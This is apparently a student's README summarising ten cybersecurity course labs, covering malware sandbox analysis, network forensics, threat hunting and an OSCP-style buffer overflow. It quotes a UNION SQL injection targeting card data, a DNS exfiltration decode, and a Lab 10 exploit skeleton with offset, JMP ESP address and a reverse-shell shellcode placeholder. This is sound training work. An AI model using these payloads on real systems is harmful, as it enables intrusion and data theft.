# Build Week U3 — Cybersecurity SOC & Malware Analysis

**Corso:** Master in Cybersecurity — EPICODE  
**Studente:** Damiano Di Biase  
**Periodo:** Build Week 3 — Unità 3  
**Focus:** Analisi malware, network forensics, threat hunting, exploit development

---

## Panoramica della settimana

La terza Build Week ha coperto l'intera catena operativa di un analista SOC e di un analista malware: dal riconoscimento di processi sospetti su un server Linux, all'estrazione di eseguibili da PCAP, fino al threat hunting su Security Onion e all'exploitation manuale di un buffer overflow. I lab sono stati eseguiti in ambienti isolati (VM sandbox, Cisco CyberOps Workstation, Security Onion).

---

## Struttura repository

```
epicode-build-week-u3/
├── reports/          # Report PDF originali (10 file)
└── notes/            # Appunti e cheatsheet
```

---

## Lab 01 — Analisi Malware Statica e Dinamica

**File:** [`reports/01_malware_analysis.pdf`](reports/01_malware_analysis.pdf)

### Scenario
Ricezione di un alert su un file sospetto (`AdwereCleaner.exe`) trovato su un endpoint aziendale. Analisi in VM isolata senza accesso a internet.

### Cosa ho fatto
1. **Raccolta hash** — calcolato SHA256 del campione per identificazione univoca e ricerca su threat intel
2. **Analisi statica** — eseguiti `file` e `strings` per identificare tipo PE, import di librerie, stringhe leggibili (URL C2, registry keys, percorsi di file)
3. **PEStudio** — importato il binario per analisi delle sezioni PE, import table (DLL caricate), indicatori di compromissione statici, entropy (packaging/packing)
4. **Analisi dinamica** — eseguito in sandbox con Process Monitor attivo; osservati processi figli creati, chiavi di registro scritte, connessioni di rete tentate
5. **IOC extraction** — raccolti hash, IP/domini contattati, percorsi di file scritti, chiavi di registro modificate
6. **Remediation** — quarantena del file, blacklist hash, isolamento endpoint

### Tool utilizzati
`file`, `strings`, PEStudio, Process Monitor, VM sandbox isolata

---

## Lab 02 — Analisi Processi su Server Linux

**File:** [`reports/02_server_linux.pdf`](reports/02_server_linux.pdf)

### Scenario
Accesso a una Cisco CyberOps Workstation (Linux). Identificazione dei servizi in ascolto e verifica della raggiungibilità tramite connessione manuale.

### Cosa ho fatto
1. **`ps aux`** — elencati tutti i processi in esecuzione, identificato nginx (PID 395) e sshd (PID 277)
2. **`netstat -tunap`** — mappati le porte in ascolto:
   - TCP/80 → nginx (PID 395) — web server
   - TCP/22 → sshd (PID 277) — SSH
   - UDP/68 → client DHCP (non testabile con telnet, è UDP)
3. **`telnet localhost 80`** — verificata connettività HTTP; risposta `400 Bad Request` conferma che nginx risponde
4. **`telnet localhost 22`** — verificata connettività SSH; banner `SSH-2.0-OpenSSH_*` confermato
5. **Analisi UDP** — spiegato perché UDP/68 (DHCP client) non è testabile con telnet (protocollo connectionless)

### Concetti chiave appresi
- Differenza TCP (connection-oriented, testabile con telnet) vs UDP (connectionless)
- Lettura della colonna PID in netstat per correlare porta → processo
- Identificazione di servizi legittimi vs anomalie

### Tool utilizzati
`ps`, `netstat`, `telnet`

---

## Lab 03 — Filesystem e Permessi Linux

**File:** [`reports/03_filesystem_permessi.pdf`](reports/03_filesystem_permessi.pdf)

### Scenario
Gestione di un secondo disco collegato alla VM. Mount manuale, configurazione permessi, comprensione di symlink vs hard link.

### Cosa ho fatto
1. **`lsblk`** — identificato il secondo dispositivo (`/dev/sdb1`) non montato
2. **Mount** — `mkdir ~/second_drive && mount /dev/sdb1 ~/second_drive/` — disco reso accessibile
3. **Permessi con chmod** — applicato `chmod 665` a una directory:
   - Owner: read+write (6)
   - Group: read+write (6)
   - Others: read+execute (5)
4. **`chown`** — modificato proprietario e gruppo del file/directory
5. **Symlink vs Hard link:**
   - `ln -s target link_name` → symlink: puntatore al percorso; se il file originale viene rinominato o spostato, il link si rompe
   - `ln target link_name` → hard link: puntatore diretto all'inode; sopravvive alla rinomina o allo spostamento del file originale perché entrambi condividono lo stesso inode
6. **Lettura dei permission bits** — analisi della stringa `rwxr-xr--` e conversione in ottale

### Concetti chiave appresi
- Il filesystem Linux usa inode come riferimento fisico dei file
- Hard link = alias allo stesso inode; symlink = alias al percorso
- I permessi ottali e la loro lettura (r=4, w=2, x=1)

### Tool utilizzati
`lsblk`, `mount`, `chmod`, `chown`, `ln`

---

## Lab 04 — HTTP vs HTTPS con Wireshark e tcpdump

**File:** [`reports/04_http_https_wireshark.pdf`](reports/04_http_https_wireshark.pdf)

### Scenario
Cattura del traffico di rete durante login su sito HTTP e sito HTTPS, per dimostrare la differenza di sicurezza tra i due protocolli.

### Cosa ho fatto
1. **Cattura con tcpdump:**
   ```bash
   tcpdump -i enp0s3 -s 0 -w httpdump.pcap
   ```
   - `-i enp0s3` — interfaccia di rete da monitorare
   - `-s 0` — cattura il pacchetto intero (snapshot length illimitata)
   - `-w httpdump.pcap` — salva su file per analisi offline con Wireshark

2. **Analisi HTTP (porta 80):**
   - Aperto il PCAP in Wireshark
   - Filtro: `http.request.method == "POST"`
   - Nel corpo del POST ho trovato in chiaro: `uid=Admin&passw=Admin`
   - Credenziali completamente leggibili da chiunque intercetti il traffico

3. **Analisi HTTPS (porta 443):**
   - Stesso flusso con TLS attivo
   - Il payload mostra solo `Encrypted Application Data` — dati illeggibili senza la chiave privata
   - L'handshake TLS è visibile (Client Hello, Server Hello, Certificate) ma il contenuto è cifrato

### Dimostrazione pratica
Questo lab ha dimostrato concretamente perché HTTP è insicuro per l'invio di credenziali: un attaccante in posizione di MITM (man-in-the-middle) o con accesso al segmento di rete può leggere username e password in chiaro. HTTPS con TLS rende impossibile questa lettura senza la chiave.

### Tool utilizzati
`tcpdump`, Wireshark (filtri HTTP, Follow TCP Stream)

---

## Lab 05 — Analisi Sandbox con ANY.RUN (Due Campioni)

**File:** [`reports/05_esercizio_b.pdf`](reports/05_esercizio_b.pdf)

### Scenario
Analisi dinamica di due campioni malware reali tramite la piattaforma online ANY.RUN, che esegue il file in una VM e registra comportamento, processi, connessioni di rete e modifiche al registro.

---

### Campione 1 — Vidar Stealer (`66bddfcb52736_vidar.exe`)

| Campo | Valore |
|---|---|
| Verdetto ANY.RUN | MALICIOUS — Score 100/100 |
| Famiglia | Vidar Stealer |
| PID principale | 6780 |
| Tag | stealer, telegram, trojan |

**Cos'è Vidar:**  
Information stealer attivo dal 2018, venduto nel dark web come MaaS (Malware-as-a-Service) a 250-700 USD. Scritto in C++, discendente di Arkei stealer.

**Comportamento osservato:**
- Spawna processi figli di `RegAsm.exe` (.NET tool legittimo usato come cover)
- **T1012** Query Registry — legge nome computer e lingue di sistema
- **T1082** System Information Discovery — profila l'ambiente operativo
- Si auto-elimina dopo l'esecuzione (anti-forensics)
- 9 operazioni di sincronizzazione con server C2
- Ruba credenziali browser, cronologia, wallet crypto, messaggi, cattura screenshot
- Non agisce se rileva sistema in Russia/ex-URSS (geo-fence)

**Remediation:**
- Quarantena immediata + blocco processi `RegAsm.exe` figli
- Blacklist SHA-256 su tutti gli endpoint via EDR
- Analisi log di rete per connessioni C2 outbound già avvenute
- **Reset obbligatorio** di tutte le password dell'utente (browser, email, VPN, accessi aziendali)
- Verifica wallet crypto per transazioni non autorizzate

---

### Campione 2 — Trojan.MSIL/Jalapeno (`MSG.exe`)

| Campo | Valore |
|---|---|
| Hash SHA-256 | `325396d5ffca8546730b9a56c2d0ed99238d48b5e1c3c49e7d027505ea13b8d1` |
| Verdetto VirusTotal | 56/72 vendor — Malevolo |
| Famiglia | msil, jalapeno, stealerc |
| Community Score | -10 |

**Cos'è Jalapeno:**  
Trojan .NET/MSIL con componente stealer-C (furto dati + remote control). Rilevato da 56/72 antivirus su VirusTotal.

**Comportamento osservato:**
- **Persistence** — sopravvive al riavvio (chiavi registro o task pianificate)
- **Spreader** — si propaga tramite USB o condivisioni di rete (movimento laterale)
- **Detect-debug-environment** — verifica presenza di debugger/sandbox prima di agire
- **Checks-cpu-name** — rileva VM tramite nome processore (evasione)
- **Long-sleeps** — attese prolungate per eludere analisi sandbox (timeout-based evasion)
- **Calls-WMI** — raccoglie informazioni sistema tramite Windows Management Instrumentation
- **Checks-user-input** — monitoraggio attività utente (potenziale keylogging)

**Remediation:**
- Isolamento immediato dell'endpoint dalla rete
- Scansione di tutti i dispositivi USB collegati e condivisioni di rete accessibili
- Ricerca di task pianificate e chiavi `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` anomale
- Analisi log Active Directory per rilevare movimento laterale già avvenuto

---

### Confronto tra i due campioni

| Caratteristica | Vidar | Jalapeno |
|---|---|---|
| Tipo | Information Stealer | Trojan / Stealer-C |
| Verdetto | 100/100 | 56/72 vendor |
| Furto credenziali | Sì | Sì |
| Persistenza | No | Sì |
| Anti-sandbox | Auto-eliminazione | Long-sleep + debug check |
| Diffusione laterale | No | Sì (spreader) |
| Linguaggio | C++ | .NET/MSIL |
| C2 communication | Sì (confermata) | Probabile |

### Tool utilizzati
ANY.RUN (sandbox dinamica), VirusTotal

---

## Lab 06 — Estrazione Eseguibile da PCAP (Nimda)

**File:** [`reports/06_pcap_executable_extraction.pdf`](reports/06_pcap_executable_extraction.pdf)

### Scenario
Analisi del file `nimda.download.pcap` per identificare e estrarre un eseguibile malevolo trasferito via HTTP.

### Cosa ho fatto
1. **Analisi del PCAP in Wireshark:**
   - Identificato il TCP three-way handshake: SYN → SYN-ACK → ACK
   - Seguito da richiesta `HTTP GET` per scaricare un file

2. **Estrazione del file:**
   - Menu: `File → Export Objects → HTTP`
   - Wireshark ha mostrato l'oggetto scaricato: `W32.Nimda.Amm.exe`
   - Salvato il file per analisi successiva

3. **Analisi del file estratto:**
   ```bash
   file W32.Nimda.Amm.exe
   ```
   Output: `PE32+ executable (console) x86-64, for MS Windows`
   
   Analisi approfondita: il file è in realtà una copia rinominata di `cmd.exe` (shell di Windows), non il worm Nimda originale — ma il pattern di scaricamento via HTTP su rete non sicura è identico.

4. **Ricostruzione della catena di attacco:**
   - Attaccante ha servito il file da un server HTTP
   - Vittima (o malware già presente) ha scaricato il PE32 tramite GET
   - Il traffico è transitato in chiaro, quindi ricostruibile da PCAP

### Concetti chiave appresi
- Wireshark può riassemblare stream TCP e ricostruire file trasferiti
- Export Objects funziona per HTTP, SMB, FTP, DICOM
- Anche file "legittimi" come cmd.exe possono essere usati come payload (LOLBins)

### Tool utilizzati
Wireshark (Export Objects > HTTP), `file`

---

## Lab 07 (Bonus) — Threat Actor: SQL Injection + DNS Exfiltration

**File:** [`reports/07_bonus_http_dns_actor.pdf`](reports/07_bonus_http_dns_actor.pdf)

### Scenario
Analisi forense su Security Onion / Kibana / Zeek per identificare un threat actor che ha condotto un attacco in due fasi: SQL injection per furto dati, poi DNS exfiltration per esfiltrazione.

### Cosa ho fatto

#### Fase 1 — SQL Injection
- Analisi dei log HTTP in Kibana/Zeek
- Identificata la query di injection nel campo username:
  ```
  username='+union+select+ccid,ccnumber,ccv,expiration,null+from+credit_cards--
  ```
- L'attacco ha usato `UNION SELECT` per accedere alla tabella `credit_cards`
- Esfiltrati **5 record di carte di credito** (ccid, numero carta, CVV, scadenza)

#### Fase 2 — DNS Exfiltration
- Analisi dei log DNS in Kibana/Zeek
- Identificate query DNS con sottodomini anomali contenenti stringhe hex-encoded:
  ```
  4f46464943....<dominio-attaccante>.com
  ```
- Decodifica con:
  ```bash
  echo "4f46464943..." | xxd -r -p
  ```
  Output: `"CONFIDENTIAL DOCUMENT DO NOT SHARE"`
- L'attaccante stava usando richieste DNS come canale covert per esfiltrare dati

### Concetti chiave appresi
- SQL Injection UNION-based per estrazione di tabelle non previste
- DNS exfiltration: i query DNS raramente vengono bloccati dai firewall — canale ideale per esfiltrazione covert
- Zeek/Bro crea log strutturati (conn.log, http.log, dns.log) analizzabili in Kibana
- Indicatori di DNS exfiltration: sottodomini molto lunghi, alto volume di query verso lo stesso dominio, caratteri esadecimali nei sottodomini

### Tool utilizzati
Security Onion, Kibana, Zeek/Bro, `xxd`

---

## Lab 08 (Bonus) — Analisi 5-Tuple: Identificazione Threat Actor FTP

**File:** [`reports/08_bonus_5tuple.pdf`](reports/08_bonus_5tuple.pdf)

### Scenario
Alert Sguil: `GPL ATTACK_RESPONSE id check returned root`. Identificare l'attaccante, la vittima e il file rubato tramite analisi 5-tuple e correlazione in Kibana.

### La 5-tuple
Ogni connessione di rete è identificata univocamente da:
1. **IP sorgente** (threat actor)
2. **Porta sorgente**
3. **IP destinazione** (vittima)
4. **Porta destinazione**
5. **Protocollo**

### Cosa ho fatto
1. **Alert Sguil:**
   - Regola: `GPL ATTACK_RESPONSE id check returned root`
   - Target: `209.165.200.235`
   - Threat actor: `209.165.201.17`

2. **Verifica in Wireshark (Follow TCP Stream):**
   - La sessione ha mostrato output di comando che includeva `root` — confermato accesso privilegiato

3. **Correlazione in Kibana (log Zeek bro_ftp):**
   - Identificata connessione FTP:
     - Sorgente: `192.168.0.11:52776`
     - Destinazione: `209.165.200.235:21` (porta FTP standard)
   - File scaricato: `confidential.txt`

4. **Ricostruzione dell'attacco:**
   - L'attaccante (209.165.201.17) ha compromesso il target (209.165.200.235) ottenendo accesso root
   - Ha poi usato FTP per esfiltare `confidential.txt`
   - L'alert Sguil ha rilevato la risposta "root" come indicatore di privilege escalation

### Concetti chiave appresi
- La 5-tuple permette di correlare eventi apparentemente distinti (IDS alert + log FTP) allo stesso incidente
- Sguil/Squert è il front-end per alert IDS in Security Onion
- Kibana + Zeek permette di "seguire" il threat actor attraverso più protocolli

### Tool utilizzati
Security Onion, Sguil, Kibana, Zeek, Wireshark

---

## Lab 09 (Extra) — Analisi Statica Sorgente Mydoom

**File:** [`reports/09_extra_mydoom_source.pdf`](reports/09_extra_mydoom_source.pdf)

### Scenario
Analisi statica del codice sorgente del worm Mydoom (2004) — il malware che ha causato il denial-of-service più costoso della storia ($38 miliardi di danni stimati). Solo analisi statica: nessuna compilazione o esecuzione.

### Cosa ho fatto
1. **Ricerca pattern SMTP e networking:**
   ```bash
   rg -n "SMTP|socket|connect|send|recv" mydoom_src/
   ```
   - Identificato il modulo di auto-propagazione via email: il worm leggeva la rubrica e si auto-inviava come allegato

2. **Ricerca funzioni di sistema e registry:**
   ```bash
   rg -n "RegSetValue|Run|CreateFile|3127" mydoom_src/
   ```
   - `RegSetValue` con chiave `Run` → persistence al riavvio
   - Porta `3127` → backdoor TCP aperta sull'host infetto per accesso remoto

3. **Mappatura MITRE ATT&CK:**
   | Tecnica | ID | Evidenza nel sorgente |
   |---|---|---|
   | Phishing/email attachment | T1566 | Modulo SMTP auto-propagation |
   | Registry Run Keys | T1547 | `RegSetValue` + `Run` key |
   | Application Layer Protocol (SMTP) | T1071 | Socket SMTP per propagazione |
   | Command Scripting | T1059 | Esecuzione comandi via backdoor |
   | Non-Standard Port | T1571 | Backdoor su porta 3127 |

### Concetti chiave appresi
- L'analisi statica del sorgente permette di mappare esattamente le tecniche MITRE senza eseguire il malware
- Mydoom combinava auto-propagazione (worm), backdoor (trojan) e DDoS (botnet)
- `rg` (ripgrep) è molto più rapido di `grep` su grandi codebase

### Tool utilizzati
`rg` (ripgrep), analisi manuale del codice C

---

## Lab 10 (Extra) — Stack Buffer Overflow (OSCP-style)

**File:** [`reports/10_extra_buffer_overflow.pdf`](reports/10_extra_buffer_overflow.pdf)

### Scenario
Exploitation di un'applicazione vulnerabile (`oscp.exe`) in ascolto su TCP/1337, seguendo la metodologia standard OSCP per buffer overflow su Windows x86.

### Metodologia step-by-step

#### Step 1 — Fuzzing e conferma crash
Inviati payload di lunghezza crescente fino a crash dell'applicazione:
- Connessione: `nc <target> 1337`
- Identificato crash con payload di circa 2000 byte
- EIP sovrascrivibile confermato: `EIP = 0x41414141` ("AAAA")

#### Step 2 — Calcolo offset preciso
```bash
# Genera pattern ciclico di 3000 byte
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 3000
```
- Inviato pattern al target
- EIP nel crash: `0x6f43396e`
- Ricerca offset:
  ```bash
  pattern_offset.rb -l 3000 -q 0x6f43396e
  ```
  **Offset trovato: 1978 byte**

#### Step 3 — Conferma controllo EIP
```python
payload = b"A" * 1978 + b"BBBB" + b"C" * 16
# → EIP = 0x42424242  ✓ (controllo confermato)
```

#### Step 4 — Identificazione badchars
Inviati tutti i byte da `\x01` a `\xff` dopo il padding:
- **Badchars trovati:** `\x00`, `\x07`, `\x2e`, `\xa0`
- Questi byte vengono truncati o modificati dall'applicazione e non possono apparire nello shellcode

#### Step 5 — Ricerca JMP ESP
Con Mona.py in Immunity Debugger:
```
!mona jmp -r esp -cpb "\x00\x07\x2e\xa0"
```
- Trovato indirizzo JMP ESP senza ASLR/DEP: **`0x625011af`**
- Questo indirizzo reindirizza l'esecuzione allo stack (dove si trova lo shellcode)

#### Step 6 — Struttura finale del payload
```python
padding    = b"A" * 1978                    # riempie il buffer fino a EIP
eip        = b"\xaf\x11\x50\x62"           # 0x625011af in little-endian
nop_sled   = b"\x90" * 32                  # NOP sled per margine di atterraggio
shellcode  = b"<msfvenom output>"           # generated: msfvenom -p windows/shell_reverse_tcp ...

payload = padding + eip + nop_sled + shellcode
```

### Concetti chiave appresi
- Stack layout: buffer → saved EBP → saved EIP → return address
- Little-endian: gli indirizzi si scrivono al contrario nei payload
- JMP ESP come pivot: sovrascrivere EIP con JMP ESP reindirizza a ESP dove c'è il nostro shellcode
- NOP sled: margine di tolleranza prima dello shellcode per compensare variazioni dello stack pointer
- Badchars: byte che corrompono il payload e devono essere esclusi dalla generazione shellcode

### Tool utilizzati
Immunity Debugger, Mona.py (`pattern_create`, `pattern_offset`, `jmp -r esp`), netcat, Python

---

## Riepilogo competenze dimostrate

| Area | Competenze |
|---|---|
| **Malware Analysis** | Analisi statica (PEStudio, strings, file), dinamica (sandbox, Process Monitor), IOC extraction, ANY.RUN, MITRE ATT&CK mapping |
| **Network Forensics** | tcpdump, Wireshark (filtri, Follow Stream, Export Objects), PCAP analysis, ricostruzione sessioni TCP |
| **Threat Hunting** | Security Onion, Kibana, Zeek/Bro, Sguil, correlazione 5-tuple, hunting DNS exfiltration, SQL injection detection |
| **Linux** | Process analysis (ps, netstat), filesystem (mount, lsblk, chmod, chown), symlink vs hard link |
| **Exploit Development** | Stack buffer overflow (fuzzing → offset → badchars → JMP ESP → shellcode), Immunity Debugger, Mona.py |
| **Threat Intelligence** | VirusTotal, MITRE ATT&CK Navigator, IOC collection, malware family identification |

---

## Tools Master List

| Tool | Lab | Categoria |
|---|---|---|
| PEStudio | 01, 05 | Malware Analysis |
| Process Monitor | 01 | DFIR |
| ANY.RUN | 05 | Sandbox dinamica |
| VirusTotal | 05 | Threat Intelligence |
| tcpdump | 04 | Network capture |
| Wireshark | 04, 06, 08 | Network analysis |
| netstat | 02 | Process/network |
| Security Onion | 07, 08 | SIEM/threat hunting |
| Kibana | 07, 08 | Log analysis |
| Zeek/Bro | 07, 08 | Network monitoring |
| Sguil | 08 | IDS alert management |
| ripgrep (rg) | 09 | Code analysis |
| Immunity Debugger | 10 | Exploit dev |
| Mona.py | 10 | Exploit dev |
| xxd | 07 | Data decoding |

---

*Damiano Di Biase — EPICODE Master in Cybersecurity*
